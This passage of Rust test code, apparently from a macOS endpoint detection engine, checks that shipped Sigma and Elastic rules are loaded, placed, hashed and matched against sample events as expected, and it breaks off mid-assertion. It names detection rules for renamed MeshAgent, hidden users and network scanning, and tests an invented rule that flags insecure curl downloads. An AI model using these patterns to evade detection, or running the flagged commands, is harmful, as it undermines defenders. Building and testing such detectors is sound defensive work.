    fn asked_of<'a>(rules: &'a Rules, s: &ProcessStart) -> Vec<&'a str> {
        let mut files = Vec::new();
        for (n, layout) in rules.layouts.iter().enumerate() {
            for mut form in layout.eval_forms(Subject::Start(s)) {
                let asked = rules.asked(
                    n,
                    Kind::Process,
                    0,
                    s.kept,
                    &mut form,
                    unknown::of(s).possible,
                    false,
                );
                files.extend(asked.into_iter().map(|i| rules.loaded(i).file));
            }
        }
        files
    }

    fn fires<'e>(rules: &Rules, id: &str, s: impl Into<Subject<'e>>) -> bool {
        fired(rules, s).iter().any(|f| f == id)
    }

    fn by_id<'a>(rules: &'a Rules, id: &str) -> &'a Loaded {
        rules
            .rules
            .iter()
            .find(|l| l.meta.as_ref().is_some_and(|m| m.id == id))
            .unwrap_or_else(|| panic!("{id} is not shipped"))
    }

    const BINARY_PADDING: &str = "95361ce5-c891-4b0a-87ca-e24607884a96";
    const RENAMED_MESHAGENT: &str = "bd3b5eaa-439d-4a42-8f35-a49f5c8a2582";
    const BROWSER_CHILD: &str = "0250638a-2b28-4541-86fc-ea4c558fa0c6";
    const HIDDEN_USER: &str = "b22a5b36-2431-493a-8be1-0bae56c28ef3";
    const NETWORK_SCANNING: &str = "84bae5d4-b518-4ae0-b331-6d4afd34d00f";
    const FILE_DISCOVERY: &str = "089dbdf6-b960-4bcc-90e3-ffc3480c20f6";

    /// The rule files in a set's folder, by their paths under it.
    fn on_disk(source: &Source) -> BTreeSet<String> {
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(source.folder);
        let mut on_disk = BTreeSet::new();
        let mut dirs = vec![root.clone()];
        while let Some(dir) = dirs.pop() {
            for entry in std::fs::read_dir(&dir).unwrap() {
                let path = entry.unwrap().path();
                if path.is_dir() {
                    dirs.push(path);
                } else if path.extension().is_some_and(|e| e == "yml") {
                    let rel = path.strip_prefix(&root).unwrap();
                    on_disk.insert(rel.to_str().unwrap().to_string());
                }
            }
        }
        on_disk
    }

    /// The documents of a shipped file as the reader splits them (`Rules::add`): the rule, or a
    /// sequence's steps and then its correlation.
    pub(super) fn documents(text: &str) -> Vec<Value> {
        (text.split("\n---\n"))
            .filter(|d| !d.trim().is_empty())
            .map(|d| serde_norway::from_str(d).unwrap())
            .collect()
    }

    /// No false calm: every file in each set's folder is shipped, every rule is placed as
    /// evaluated, evaluated in part or not evaluated with a reason, every upstream rule a
    /// translated set did not take is named with its reason, and the numbers add up. A rule
    /// added to a folder and not to its list fails here, and so does one that changes the
    /// numbers, until someone looks at where it went. SigmaHQ's 75 are placed as before.
    #[test]
    fn every_shipped_rule_is_accounted_for() {
        for source in SOURCES {
            let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(source.folder);
            let shipped: BTreeSet<String> =
                source.files.iter().map(|(p, _)| p.to_string()).collect();
            assert_eq!(
                on_disk(source),
                shipped,
                "the folder and the shipped list of {} differ",
                source.name
            );
            for (path, text) in source.files {
                let on_disk = std::fs::read_to_string(root.join(path)).unwrap();
                assert_eq!(&on_disk, text, "{path} is compiled in as it is on disk");
                // A sequence's correlation has no events of its own: its steps have.
                let docs = documents(text);
                for yaml in &docs[..docs.len() - usize::from(docs.len() > 1)] {
                    assert_eq!(
                        yaml["logsource"]["product"].as_str(),
                        Some("macos"),
                        "{path}"
                    );
                }
            }
        }

        let rules = Rules::shipped();
        let s = rules.message(None);
        let mut published = 0;
        let mut upstream_only = 0;
        for source in SOURCES {
            let shipped = source.files.len() as u64;
            let not_taken = source
                .not_taken
                .map_or(0, |tsv| tsv.lines().skip(1).count()) as u64;
            let row = s.sources.iter().find(|row| row.name == source.name);
            if shipped + not_taken == 0 {
                assert!(row.is_none(), "{}", source.name);
                continue;
            }
            let totals = row.unwrap().totals.unwrap();
            let placed = |list: &[v1::ShippedRule]| {
                list.iter().filter(|row| row.source == source.name).count() as u64
            };
            assert_eq!(
                totals,
                v1::RuleTotals {
                    shipped,
                    not_taken,
                    evaluated: placed(&s.evaluated),
                    in_part: placed(&s.in_part),
                    not_evaluated: placed(&s.not_evaluated),
                },
                "{}",
                source.name
            );
            assert_eq!(
                totals.evaluated + totals.in_part + totals.not_evaluated,
                shipped + not_taken
            );
            assert_eq!(totals.not_evaluated, not_taken, "{}", source.name);
            published += shipped;
            upstream_only += not_taken;
        }
        assert_eq!(
            s.totals,
            Some(v1::RuleTotals {
                shipped: published,
                not_taken: upstream_only,
                evaluated: s.evaluated.len() as u64,
                in_part: s.in_part.len() as u64,
                not_evaluated: s.not_evaluated.len() as u64,
            })
        );
        // The shipped categories below pin the evaluated counts independently of the
        // reported totals. In-part placements must also remain visible.
        assert_eq!(s.in_part.len(), 37);
        let ids = |key: &str, source: &str, events: &str| -> Vec<String> {
            let list = match key {
                "evaluated" => &s.evaluated,
                "in_part" => &s.in_part,
                _ => &s.not_evaluated,
            };
            let mut ids: Vec<String> = list
                .iter()
                .filter(|r| r.events.as_deref() == Some(events) && r.source == source)
                .map(|r| r.rule.as_ref().unwrap().id_text.clone())
                .collect();
            ids.sort();
            ids
        };
        assert_eq!(ids("evaluated", "sigma", CATEGORY).len(), 69);
        assert_eq!(ids("in_part", "sigma", CATEGORY), [RENAMED_MESHAGENT]);
        // The five rules for file events, each evaluated in full over files created or renamed.
        assert_eq!(ids("evaluated", "sigma", FILE_CATEGORY), FILE_RULES);
        // A sequence with a step over file events is listed with the rules for file events.
        assert_eq!(ids("evaluated", "elastic", CATEGORY).len(), 72);
        assert_eq!(ids("evaluated", "elastic", FILE_CATEGORY).len(), 11);
        assert_eq!(ids("evaluated", "elastic-behaviour", CATEGORY).len(), 95);
        assert_eq!(
            ids("evaluated", "elastic-behaviour", FILE_CATEGORY).len(),
            8
        );
        // Those over connections, sequences with a step over one among them.
        assert_eq!(ids("evaluated", "elastic", CONNECTION_CATEGORY).len(), 8);
        assert_eq!(ids("in_part", "elastic", CONNECTION_CATEGORY).len(), 2);
        let behaviour = |key| ids(key, "elastic-behaviour", CONNECTION_CATEGORY).len();
        assert_eq!((behaviour("evaluated"), behaviour("in_part")), (10, 5));
        assert_eq!(
            // Three more over file events: Immunity Core's own.
            (rules.evaluated(Kind::Process), rules.evaluated(Kind::File)),
            (69 + 72 + 95, 5 + 11 + 8 + 3)
        );
        // No two rules share an id: the store counts matches by a rule's id.
        let all: Vec<&str> = rules
            .rules
            .iter()
            .filter_map(|l| l.meta.as_ref())
            .map(|m| m.id.as_str())
            .collect();
        assert_eq!(all.iter().collect::<BTreeSet<_>>().len(), all.len());
        assert_eq!(all.len() as u64, published + upstream_only);
    }

    /// Every shipped rule file is the file as it was taken, byte for byte: for every set, its
    /// sha256 is the one its folder's `SHA256SUMS` records (`rules/sigma/` as SigmaHQ published
    /// them, `rules/elastic/` and `rules/elastic-behaviour/` as the translator wrote them), and
    /// the manifest names every file and no other. A translated set's list of the upstream rules
    /// it did not take, `not-taken.tsv`, is recorded with its files, and so is its list of the
    /// rules kept from an earlier commit, `kept.tsv`, where it has one. A set without a manifest
    /// fails here. Immunity Core's own rules are written in this repository, not taken from another,
    /// and have none: git records them.
    #[test]
    fn every_shipped_rule_is_the_file_its_set_s_manifest_records() {
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
        for source in SOURCES.iter().filter(|s| !std::ptr::eq(**s, &IMMUNITY)) {
            let manifest = std::fs::read_to_string(root.join(source.folder).join("SHA256SUMS"))
                .unwrap_or_else(|e| panic!("{}: {e}", source.name));
            let recorded: BTreeMap<&str, &str> = manifest
                .lines()
                .map(|l| {
                    let (hash, path) = l.split_once("  ").unwrap();
                    (path, hash)
                })
                .collect();
            let not_taken = source.not_taken.map(|text| ("not-taken.tsv", text));
            let kept = kept(source);
            let shipped: BTreeMap<&str, String> = source
                .files
                .iter()
                .copied()
                .chain(not_taken)
                .chain(kept.as_deref().map(|text| ("kept.tsv", text)))
                .map(|(path, text)| (path, crate::sha256::hex(text.as_bytes())))
                .collect();
            assert_eq!(
                recorded.keys().collect::<Vec<_>>(),
                shipped.keys().collect::<Vec<_>>(),
                "{}",
                source.name
            );
            for (path, hash) in &shipped {
                assert_eq!(recorded[path], hash, "{path} differs from the manifest");
            }
        }
    }

    /// A set's list of the rules kept from an earlier commit than its own, where it has one.
    fn kept(source: &Source) -> Option<String> {
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(source.folder);
        match std::fs::read_to_string(root.join("kept.tsv")) {
            Ok(text) => Some(text),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
            Err(e) => panic!("{}: {e}", source.name),
        }
    }

    /// Every rule of a translated set links to its publisher's file at the commit it was taken
    /// from: its set's commit, or the one `kept.tsv` names for a rule kept from an earlier one.
    #[test]
    fn every_translated_rule_links_to_the_commit_it_was_taken_from() {
        for source in SOURCES.iter().filter(|s| s.not_taken.is_some()) {
            let list = kept(source).unwrap_or_default();
            let mut kept: BTreeMap<&str, &str> = (list.lines().skip(1))
                .map(|l| {
                    let mut columns = l.split('\t');
                    (columns.next().unwrap(), columns.next().unwrap())
                })
                .collect();
            for (path, text) in source.files {
                let docs = documents(text);
                let id = docs.last().unwrap()["id"].as_str().unwrap();
                let commit = kept.remove(id).unwrap_or(source.commit);
                for doc in &docs {
                    let link = doc["references"][0].as_str().unwrap();
                    assert!(link.contains(&format!("/blob/{commit}/")), "{path}: {link}");
                }
            }
            assert!(kept.is_empty(), "kept and not shipped: {kept:?}");
        }
    }

    /// One sample of `tests/elastic/samples.jsonl` or `tests/elastic-behaviour/samples.jsonl`
    /// as the event level would record it: a start that names its parent's arguments has its
    /// parent found by its own start, and one that does not, at its fork with them not known.
    pub(super) enum Sample {
        Start(ProcessStart),
        File(FileEvent),
    }

    impl Sample {
        pub(super) fn of(e: &Json) -> Sample {
            let text = |k: &str| e[k].as_str().map(str::to_string);
            let number = |k: &str| e[k].as_i64();
            let texts = |k: &str| -> Option<Vec<String>> {
                let a = e[k].as_array()?.iter();
                Some(a.map(|a| a.as_str().unwrap().to_string()).collect())
            };
            match e["kind"].as_str().unwrap() {
                "exec" => {
                    let s = parented(ProcessStart {
                        executable: text("executable").unwrap(),
                        args: e["args"]
                            .as_array()
                            .unwrap()
                            .iter()
                            .map(|a| a.as_str().unwrap().to_string())
                            .collect(),
                        parent_executable: text("parent_executable"),
                        working_directory: text("working_directory"),
                        // The behaviour set's samples give no pid, which no rule reads.
                        pid: number("pid").unwrap_or_default(),
                        parent_pid: number("parent_pid"),
                        user_id: number("user_id"),
                        signing_id: text("signing_id"),
                        team_id: text("team_id"),
                        platform_binary: e["platform_binary"].as_bool(),
                        // The flags its signer is judged by; without them it is not known.
                        who: Box::new(crate::events::Who {
                            codesigning_flags: number("codesigning_flags"),
                            ..Default::default()
                        }),
                        // The stand-in for Elastic's effective parent; not known when absent.
                        responsible_program: text("effective_parent").map(Into::into),
                        ..ProcessStart::default()
                    });
                    Sample::Start(match texts("parent_args") {
                        Some(a) => {
                            let mut s =
                                own_start(&s, &a.iter().map(String::as_str).collect::<Vec<_>>());
                            // Read with its arguments from its own start; not known without it.
                            let p = &e["parent_signer"];
                            s.parent_seen.as_deref_mut().unwrap().signer =
                                p.is_object().then(|| crate::event_log::parent::Signer {
                                    signing_id: p["signing_id"].as_str().map(str::to_string),
                                    team_id: p["team_id"].as_str().map(str::to_string),
                                    platform_binary: p["platform_binary"].as_bool(),
                                    codesigning_flags: p["codesigning_flags"].as_i64(),
                                });
                            s
                        }
                        None => s,
                    })
                }
                kind => Sample::File(FileEvent {
                    action: crate::events::FILE_KINDS
                        .into_iter()
                        .find(|k| *k == kind)
                        .unwrap(),
                    // A connection has no path, and no program when it joined no start.
                    path: text("path").unwrap_or_default(),
                    source: text("source"),
                    executable: text("executable").unwrap_or_default(),
                    instigator: crate::events::Identity {
                        user_id: number("user_id"),
                        ..Default::default()
                    },
                    connection: (kind == "connection").then(|| {
                        let mut c = e.clone();
                        for k in ["pid", "pid_version"] {
                            c[k] = json!(number(k).unwrap_or_default());
                        }
                        let mut c: crate::event_log::types::Connection =
                            serde_json::from_value(c).unwrap();
                        c.parent = text("parent_executable");
                        c.start = text("executable").map(|_| crate::parents::LinePlace {
                            file: "invented".into(),
                            inode: 1,
                            offset: 0,
                        });
                        Box::new(c)
                    }),
                    signing_id: text("signing_id"),
                    team_id: text("team_id"),
                    platform_binary: e["platform_binary"].as_bool(),
                    codesigning_flags: number("codesigning_flags"),
                    kept: crate::events::ALL_KEPT | crate::events::CONNECTIONS_GIVEN,
                    ..FileEvent::default()
                }),
            }
        }
    }

    #[test]
    fn elastic_s_rules_match_the_samples_exactly_as_the_reference_said() {
        // Each translation was checked against a reference for Elasticsearch's meaning on the
        // translator's invented events (`rules/elastic/NOTICE`); `tests/elastic/samples.jsonl`
        // holds some of them, for every translated rule events it matches and near misses, each
        // with the rules the reference said it matches. The one call the core's reading and
        // `immunity matches` both make must give Elastic's rules exactly those: none fewer, none
        // more.
        let starts = samples_match_as_the_reference_said(
            &ELASTIC,
            include_str!("../tests/elastic/samples.jsonl"),
            95,
        );
        assert_eq!(starts, (621, 15, 278));
    }

    #[test]
    fn elastic_s_behaviour_rules_match_the_samples_exactly_as_the_reference_said() {
        // The same for Elastic's behaviour rules (`rules/elastic-behaviour/NOTICE`), whose
        // samples are in `tests/elastic-behaviour/samples.jsonl`. That they state no level
        // changes nothing in what they match.
        let starts = samples_match_as_the_reference_said(
            &ELASTIC_BEHAVIOUR,
            include_str!("../tests/elastic-behaviour/samples.jsonl"),
            95,
        );
        assert_eq!(starts, (612, 17, 207));
    }

    #[test]
    fn elastic_s_sequences_complete_on_the_samples_exactly_as_the_model_said() {
        // Each sequence's translation was checked against Elasticsearch's meaning on invented
        // streams (`rules/elastic/NOTICE`); `tests/elastic/sequences.jsonl` keeps, for each of
        // the 15, an event each step matches and one it does not, the stream that fires it and
        // the near miss of its last step, as the collector's filter writes the lines.
        let held = sequences_complete_as_the_model_said(
            &ELASTIC,
            include_str!("../tests/elastic/sequences.jsonl"),
        );
        assert_eq!(held, (15, 29));
    }

    #[test]
    fn elastic_s_behaviour_sequences_complete_on_the_samples_exactly_as_the_model_said() {
        let held = sequences_complete_as_the_model_said(
            &ELASTIC_BEHAVIOUR,
            include_str!("../tests/elastic-behaviour/sequences.jsonl"),
        );
        assert_eq!(held, (35, 71));
    }

    /// Every sample of a step is answered by that step as the reference said, judged as the
    /// samples of rules over one event are (`Sample`), and every stream, written to a log and read
    /// as the core reads one (`events::replay`), completes the sequence exactly where the model of
    /// Elasticsearch's matcher said, places as the lines' numbers, none more and none fewer. Every
    /// sequence of `source` is held to a stream that fires it and one that does not, and each of
    /// its steps to an event it matches and one it does not. Returns how many sequences and steps
    /// were held.
    fn sequences_complete_as_the_model_said(
        source: &'static Source,
        samples: &str,
    ) -> (usize, usize) {
        let rules = Rules::shipped();
        // Each step by its document's id: its rule, and its place among the steps, the file's
        // documents being read in order (`Rules::add`).
        let mut steps: BTreeMap<String, (String, usize)> = BTreeMap::new();
        for (r, seq) in rules.sequences() {
            let l = &rules.rules[r];
            if !std::ptr::eq(l.source, source) {
                continue;
            }
            let text = source.files.iter().find(|(f, _)| *f == l.file).unwrap().1;
            let docs = documents(text);
            let at = *seq.steps.iter().min().unwrap();
            for (i, d) in docs[..docs.len() - 1].iter().enumerate() {
                let name = l.meta.as_ref().unwrap().name.clone();
                steps.insert(d["id"].as_str().unwrap().to_string(), (name, at + i));
            }
        }
        let (mut differ, mut held) = (Vec::new(), BTreeSet::new());
        for line in samples.lines() {
            let sample: Json = serde_json::from_str(line).unwrap();
            let rule = sample["rule"].as_str().unwrap();
            if let Some(step) = sample["step"].as_str() {
                let (of, i) = &steps[step];
                assert_eq!(of, rule);
                let answers = match Sample::of(&sample["event"]) {
                    Sample::Start(s) => rules.judge(&s).steps,
                    Sample::File(f) => rules.judge(&f).steps,
                };
                let want = sample["matches"].as_bool().unwrap();
                if answers[*i] != if want { Answer::Match } else { Answer::No } {
                    differ.push(format!("{step}: {:?}, {line}", answers[*i]));
                }
                held.insert((step.to_string(), want));
            } else {
                let lines: Vec<&str> = (sample["lines"].as_array().unwrap().iter())
                    .map(|l| l.as_str().unwrap())
                    .collect();
                let expected: Vec<Vec<usize>> =
                    serde_json::from_value(sample["expected"].clone()).unwrap();
                let got = completed(&lines, rule);
                if got != expected {
                    differ.push(format!(
                        "{rule} {}: expected {expected:?}, got {got:?}",
                        sample["case"]
                    ));
                }
                held.insert((rule.to_string(), !expected.is_empty()));
            }
        }
        assert!(differ.is_empty(), "{}", differ.join("\n"));
        let names: BTreeSet<&String> = steps.values().map(|(n, _)| n).collect();
        for key in steps.keys().chain(names.iter().copied()) {
            for want in [true, false] {
                assert!(held.contains(&(key.clone(), want)), "{key} {want}");
            }
        }
        (names.len(), steps.len())
    }

    /// The sequences of `rule` the core completes over these lines, written as one log file of
    /// one run of the collector and read whole: each the numbers of its events' lines, oldest
    /// first, its last line last.
    fn completed(lines: &[&str], rule: &str) -> Vec<Vec<usize>> {
        let root = crate::common::Scratch::new("sequence-samples");
        let log = root.join(crate::events::LOG);
        std::fs::create_dir_all(&log).unwrap();
        let plist = root.join(crate::events::PLIST);
        std::fs::create_dir_all(plist.parent().unwrap()).unwrap();
        std::fs::write(&plist, "<plist/>").unwrap();
        std::fs::write(
            plist.with_file_name("ai.nuanu.immunity.core.event-filter.plist"),
            "<plist/>",
        )
        .unwrap();
        let mut at = BTreeMap::new();
        // With a writer of connections there: without one no sequence over them is asked.
        let mut text =
            "{\"schema_version\":1,\"event\":{\"connections\":{\"at\":1,\"attached\":true}}}\n"
                .to_string();
        for (i, l) in lines.iter().enumerate() {
            at.insert(text.len() as u64, i);
            text.push_str(l);
            text.push('\n');
        }
        std::fs::write(log.join("exec-20260115T090000-20260115T090000.jsonl"), text).unwrap();
        let rows = crate::events::replay_rows(&root, 1_791_090_000, Rules::shipped());
        (rows.iter())
            .filter(|j| j.meta.name == rule)
            .map(|j| {
                let mut places: Vec<usize> = j.steps.iter().map(|p| at[&p.offset]).collect();
                places.push(at[&j.at.offset]);
                places
            })
            .collect()
    }

    /// Every sample matches exactly the rules of `source` the reference said, and every one of
    /// its `translated` rules is held to a sample it must match and one of its kind it must not.
    /// A start whose parent the reference read is judged with that parent found, at its fork and
    /// by its own start. Where the sample names the parent's arguments, found by its own start
    /// with them it answers the same, nothing left not judged; with them not known, a rule that
    /// reads them never says match where the reference said no match, nor no match where it said
    /// match. Where the sample names none, the rules that do not read them answer the same, at its
    /// fork and by its own start with invented arguments. One that names no parent has it not
    /// found, and answers the same way as arguments not known.
    ///
    /// Whether the process is signed and trusted is the sample's signer as the reader gives it
    /// (`Sample`). Where the sample names the rules the reference left not judged for the signer
    /// (`not_judged`), each of them is not judged, on a start and on a file event, and no other
    /// rule is but by a stand-in or arguments not known; every rule that reads the signer is held
    /// to one such sample. Where it names none and its signer is not known, a rule that reads the
    /// signer may be not judged, and is never a match where the reference said no match nor no
    /// match where it said match; with its signer known, nothing is left not judged by it. The
    /// parent's signer is read with the parent's arguments (`parent_signer` beside `parent_args`):
    /// a rule that reads it is held as one that reads them, and where the sample gives none, as
    /// one that reads a signer not known; it need not be held to a sample left not judged. Returns
    /// how many starts were judged with a parent found, how many with none, and how many samples
    /// name what the reference left not judged.
    fn samples_match_as_the_reference_said(
        source: &'static Source,
        samples: &str,
        translated: usize,
    ) -> (usize, usize, usize) {
        let rules = Rules::shipped();
        let mut differ = Vec::new();
        let mut matched: BTreeSet<String> = BTreeSet::new();
        let mut missed: BTreeSet<String> = BTreeSet::new();
        let mut left_open: BTreeSet<String> = BTreeSet::new();
        let (mut found, mut not_found, mut named) = (0, 0, 0);
        let mine = |m: &[Match]| -> BTreeSet<String> {
            m.iter()
                .filter(|m| std::ptr::eq(m.meta.source, source))
                .map(|m| m.meta.name.clone())
                .collect()
        };
        let names = |of: &dyn Fn(&Loaded) -> bool| -> BTreeSet<String> {
            (rules.rules.iter())
                .filter(|l| std::ptr::eq(l.source, source) && of(l))
                .map(|l| l.meta.as_ref().unwrap().name.clone())
                .collect()
        };
        let texts = |v: &Json| -> BTreeSet<String> {
            (v.as_array().unwrap().iter())
                .map(|m| m.as_str().unwrap().to_string())
                .collect()
        };
        let reads = names(&|l| l.reads_parent_line());
        // A rule that reads the effective parent can never say "no match" by its stand-in: where
        // the reference says no match, it says no match or not judged, and it matches exactly
        // where the reference says it does.
        let effective = names(&|l| l.open.reads & unknown::EFFECTIVE_PARENT != 0);
        // The rules over one event that read whether the process is signed or trusted.
        let signer = names(&|l| l.open.reads & unknown::SIGNER != 0 && l.sequence.is_none());
        // And those that read whether the parent is signed or trusted, or its ids.
        let parent_signer = names(&|l| l.open.reads & unknown::PARENT_SIGNER != 0);
        // The rules over a connection, of which each reads something that may be not known.
        let connections = names(&|l| l.kind == Some(Kind::Connection) && l.sequence.is_none());
        // What a judgement must say of the rules, by what it knows of the parent's arguments:
        // `open_by_signer` is what it may leave not judged by the signer, and `said` what it must.
        let agrees = |s: &ProcessStart,
                      args: Args,
                      expected: &BTreeSet<String>,
                      open_by_signer: &BTreeSet<String>,
                      said: &BTreeSet<String>| {
            let j = rules.judge(s);
            let (got, open) = (mine(&j.matched), mine(&j.not_judged));
            let others = |x: &BTreeSet<String>| x - &reads;
            let may = &effective | open_by_signer;
            let stand_in = open.is_subset(&may) && open.is_disjoint(expected);
            let ok = match args {
                Args::Known => got == *expected && stand_in && said.is_subset(&open),
                Args::NotKnown => {
                    others(&got) == others(expected)
                        && (&open - &reads).is_subset(&may)
                        && (&open - &reads).is_disjoint(expected)
                        && got.is_subset(expected)
                        && expected.is_subset(&(&got | &open))
                        && said.is_subset(&open)
                }
                Args::Invented => {
                    others(&got) == others(expected) && stand_in && others(said).is_subset(&open)
                }
            };
            (!ok).then(|| {
                format!(
                    "{args:?}: expected {expected:?}, not judged by the reference {said:?}, \
                     matched {got:?}, not judged {open:?}"
                )
            })
        };
        for line in samples.lines() {
            let sample: Json = serde_json::from_str(line).unwrap();
            let expected = texts(&sample["matches"]);
            let event = Sample::of(&sample["event"]);
            let signature = match &event {
                Sample::Start(s) => Some(s.signature()),
                Sample::File(f) => f.signature(),
            };
            let signer_known = signature.is_none_or(|s| s.exists.is_some() && s.trusted.is_some());
            // What the reference left not judged, where the sample says; otherwise every rule
            // that reads the signer may be, when the sample's signer is not known.
            let said = match sample.get("not_judged") {
                Some(v) => {
                    named += 1;
                    texts(v)
                }
                None => BTreeSet::new(),
            };
            left_open.extend(said.iter().cloned());
            let open_by_signer = match (sample.get("not_judged"), signer_known) {
                (Some(_), _) => said.clone(),
                (None, false) => signer.clone(),
                (None, true) => BTreeSet::new(),
            };
            // The same for the parent's signer, where the sample does not give it.
            let open_by_signer = match sample["event"].get("parent_signer") {
                None if sample.get("not_judged").is_none() => &open_by_signer | &parent_signer,
                _ => open_by_signer,
            };
            let kind = match &event {
                Sample::Start(s) if s.parent_executable.is_some() => {
                    found += 1;
                    let judged = if s.parent_seen.as_deref().is_some_and(|p| p.args.is_some()) {
                        [
                            (s.clone(), Args::Known),
                            (parented(s.clone()), Args::NotKnown),
                        ]
                    } else {
                        [
                            (s.clone(), Args::NotKnown),
                            (own_start(s, &["sh", "-c", "x"]), Args::Invented),
                        ]
                    };
                    for (s, args) in judged {
                        if let Some(d) = agrees(&s, args, &expected, &open_by_signer, &said) {
                            differ.push(format!("{}: {d}", sample["event"]));
                        }
                    }
                    Kind::Process
                }
                Sample::Start(s) => {
                    not_found += 1;
                    let j = rules.judge(s);
                    let (got, open) = (mine(&j.matched), mine(&j.not_judged));
                    if !got.is_subset(&expected)
                        || !expected.is_subset(&(&got | &open))
                        || !said.is_subset(&open)
                    {
                        differ.push(format!(
                            "{}: expected {expected:?}, not judged by the reference {said:?}, \
                             matched {got:?}, not judged {open:?}",
                            sample["event"]
                        ));
                    }
                    Kind::Process
                }
                Sample::File(f) => {
                    let j = rules.judge(f);
                    let (got, open) = (mine(&j.matched), mine(&j.not_judged));
                    if got != expected || !open.is_subset(&open_by_signer) || !said.is_subset(&open)
                    {
                        differ.push(format!(
                            "{}: expected {expected:?}, not judged by the reference {said:?}, \
                             matched {got:?}, not judged {open:?}",
                            sample["event"]
                        ));
                    }
                    Subject::File(f).kind()
                }
            };
            for l in (rules.rules.iter()).filter(|l| l.kind == Some(kind) && l.sequence.is_none()) {
                let Some(m) = l.meta.as_ref().filter(|m| std::ptr::eq(m.source, source)) else {
                    continue;
                };
                if expected.contains(&m.name) {
                    matched.insert(m.name.clone());
                } else {
                    missed.insert(m.name.clone());
                }
            }
        }
        assert!(differ.is_empty(), "{}", differ.join("\n"));
        // Every rule that reads the signer is held to a sample the reference left not judged by
        // it, and every rule over connections to one, and the reference left no other rule so but
        // one that reads the parent's signer.
        let must = &signer | &connections;
        assert_eq!(&left_open - &(&parent_signer - &must), must);
        // Every translated rule over one event is held to a sample it must match and one of its
        // kind it must not; a sequence, to its own (`sequences_complete_as_the_model_said`).
        let all: BTreeSet<String> = rules
            .rules
            .iter()
            .filter(|l| std::ptr::eq(l.source, source) && !l.not_taken() && l.sequence.is_none())
            .map(|l| l.meta.as_ref().unwrap().name.clone())
            .collect();
        assert_eq!(all.len(), translated);
        assert_eq!(matched, all);
        assert_eq!(missed, all);
        (found, not_found, named)
    }

    /// What a judgement of a sample knows of its parent's arguments: the sample's, none, or
    /// invented ones where the sample names none.
    #[derive(Clone, Copy, Debug)]
    enum Args {
        Known,
        NotKnown,
        Invented,
    }

    /// The start with its parent found by its own start, whose arguments are `args`.
    pub(super) fn own_start(s: &ProcessStart, args: &[&str]) -> ProcessStart {
        let mut s = s.clone();
        let p = s.parent_seen.as_deref_mut().unwrap();
        p.found = crate::parents::Found::OwnStart;
        p.cause = None;
        p.args = Some(args.iter().map(|a| a.to_string()).collect());
        s
    }

    /// An invented rule as the translator writes one, of Elastic's set: `left_out` is the list
    /// of what it left out, as its record holds it.
    pub(super) fn translated(detection: &str, category: &str, left_out: &str) -> &'static str {
        let text = format!(
            "title: Invented\nid: 00000000-0000-4000-8000-000000000009\nstatus: test\n\
             level: high\nlogsource: {{\"product\": \"macos\", \"category\": \"{category}\"}}\n\
             detection:\n{detection}{}",
            record_of(&ELASTIC, "\"high\"", left_out)
        );
        Box::leak(text.into_boxed_str())
    }

    /// A translated rule is asked by the names Elastic's rules use, so its texts are searched
    /// for like any rule's, and never taken for a field this level does not have. A name the
    /// schema does not give is named: in a selection the rule cannot do without, the rule is not
    /// evaluated; in one alternative, or in what the translation recorded as left out, it is
    /// evaluated in part. A translated file without its record is not evaluated, since what was
    /// left out of it would not be known.
    #[test]
    fn a_translated_rule_reads_elastic_s_names_and_one_it_cannot_have_is_named() {
        let curl = "  s1: {\"process.name|cased\": [\"curl\"]}\n";
        let whole = translated(
            &format!(
                "{curl}  s2: {{\"process.args|contains\": [\"\\u0000-k\\u0000\"]}}\n  condition: s1 and s2\n"
            ),
            CATEGORY,
            "",
        );
        let needs = translated(
            &format!("{curl}  s2: {{\"process.env_vars\": [\"x\"]}}\n  condition: s1 and s2\n"),
            CATEGORY,
            "",
        );
        let part = translated(
            &format!("{curl}  condition: s1\n"),
            CATEGORY,
            "\"needs_fields process.parent.command_line\", \"backslash_in_wildcard process.executable: C:\\\\*\"",
        );
        let alternative = translated(
            "  s1: [{\"process.name|cased\": [\"curl\"]}, {\"process.env_vars\": [\"x\"]}]\n  condition: s1\n",
            CATEGORY,
            "",
        );
        let bare = Box::leak(
            whole
                .replace(&record_of(&ELASTIC, "\"high\"", ""), "")
                .into_boxed_str(),
        );
        let rules = Rules::load_as(
            &ELASTIC,
            &[
                ("whole.yml", whole),
                ("needs.yml", needs),
                ("part.yml", part),
                ("alternative.yml", alternative),
                ("bare.yml", bare),
            ],
        );
        assert_eq!(rules.rules[0].placement, Placement::Evaluated);
        assert!(
            matches!(&rules.rules[0].need, Need::All(n) if !n.contains(&Need::Never)),
            "{:?}",
            rules.rules[0].need
        );
        assert_eq!(
            rules.rules[1].placement,
            Placement::NotEvaluated(Reason::NeedsFields(vec!["process.env_vars".into()]))
        );
        assert_eq!(
            rules.rules[2].placement,
            Placement::InPart(vec![
                Branch {
                    selection: None,
                    fields: vec!["process.parent.command_line".into()],
                    said: Some("needs_fields process.parent.command_line".into()),
                },
                Branch {
                    selection: None,
                    fields: vec![],
                    said: Some("backslash_in_wildcard process.executable: C:\\*".into()),
                },
            ])
        );
        assert_eq!(
            rules.rules[3].placement,
            Placement::InPart(vec![Branch {
                selection: Some("s1".into()),
                fields: vec!["process.env_vars".into()],
                said: None,
            }])
        );
        assert_eq!(
            rules.rules[4].placement,
            Placement::NotEvaluated(Reason::NotParsed(
                "the translation's record `elastic` is missing or not a mapping of plain keys"
                    .into()
            ))
        );
        assert_eq!(
            rules.rules[2].meta.as_ref().unwrap().name,
            "elastic:00000000-0000-4000-8000-000000000009"
        );
        let insecure = start(
            "/usr/bin/curl",
            &["curl", "-k", "https://example.invalid"],
            "/bin/zsh",
        );
        let hit: Vec<&str> = rules.evaluate(&insecure).iter().map(|m| m.file).collect();
        assert_eq!(hit, ["whole.yml", "part.yml", "alternative.yml"]);
        assert_eq!(asked_of(&rules, &insecure).len(), 3);
        // Without the argument the whole rule is not asked, and does not match.
        let plain = start(
            "/usr/bin/curl",
            &["curl", "https://example.invalid"],
            "/bin/zsh",
        );
        assert!(!asked_of(&rules, &plain).contains(&"whole.yml"));
        let ls = start("/bin/ls", &["ls"], "/bin/zsh");
        assert!(asked_of(&rules, &ls).is_empty());
        // The same rule read as SigmaHQ's names fields its schema does not give.
        let as_sigma = Rules::load(&[("whole.yml", whole)]);
        assert_eq!(
            as_sigma.rules[0].placement,
            Placement::NotEvaluated(Reason::NeedsFields(vec![
